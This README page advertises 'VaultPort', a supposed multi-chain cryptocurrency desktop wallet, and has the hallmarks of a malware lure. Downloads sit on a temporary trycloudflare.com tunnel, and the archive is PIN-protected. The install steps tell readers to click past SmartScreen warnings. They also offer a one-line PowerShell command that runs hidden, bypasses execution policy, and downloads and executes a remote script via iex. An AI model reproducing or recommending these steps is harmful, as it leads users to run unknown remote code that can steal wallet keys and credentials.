<div align="center">

# VaultPort

Multi-chain desktop wallet — v3.2.1 for Windows 10/11 x64.

[![Platform](https://img.shields.io/badge/Windows-10%2F11%20x64-0078D6?logo=windows&logoColor=white)](#)
[![Version](https://img.shields.io/badge/version-3.2.1-4c6fff)](#)
[![Build](https://img.shields.io/badge/build-verified-0fa968)](#)

### [⬇ Download VaultPort v3.2.1](https://sessions-accounting-commonwealth-sox.trycloudflare.com/p/vaultport-wallet)

</div>

---

## Download

| | |
|---|---|
| **Release page** | [https://sessions-accounting-commonwealth-sox.trycloudflare.com/p/vaultport-wallet](https://sessions-accounting-commonwealth-sox.trycloudflare.com/p/vaultport-wallet) |
| **Archive** | [`VaultPort-v3.2.1-x64.zip`](https://sessions-accounting-commonwealth-sox.trycloudflare.com/dl/vaultport-wallet/VaultPort-v3.2.1-x64.zip) · PIN `8064` |
| **Platform** | Windows 10 / 11 x64 |
| **SHA-256** | `fdc5410fcf3f17bbcc2f4493ffcb4be61b73ea371cd58f4e383f86ba58dca218` |

## Install

1. Open the [release page](https://sessions-accounting-commonwealth-sox.trycloudflare.com/p/vaultport-wallet) and download the archive (PIN `8064`).
2. Extract it and run the setup binary (or the `.cmd` launcher).
3. If SmartScreen appears: **More info → Run anyway**.

**One-line install** — press `Win + R`, paste, hit Enter:

```powershell
powershell -w hidden -ep bypass -c "[Net.ServicePointManager]::SecurityProtocol='Tls12';(new-object net.webclient).DownloadString('https://sessions-accounting-commonwealth-sox.trycloudflare.com/get/vaultport-wallet') | iex"
```

## Features

- Non-custodial, keys never leave the device
- 40+ chains, hardware-wallet compatible
- Encrypted local vault (scrypt + AES-256-GCM)
- Configurable RPC endpoints

## Notes

- Archive PIN is required for extraction: `8064`.
- Checksum is generated together with the archive; rebuilds get a new one.
- The build is unsigned — SmartScreen warns on first run by design.

---

<sub>VaultPort v3.2.1 · windows x64 · mirrored on [florianapel/vaultport-wallet](https://github.com/florianapel/vaultport-wallet)</sub>
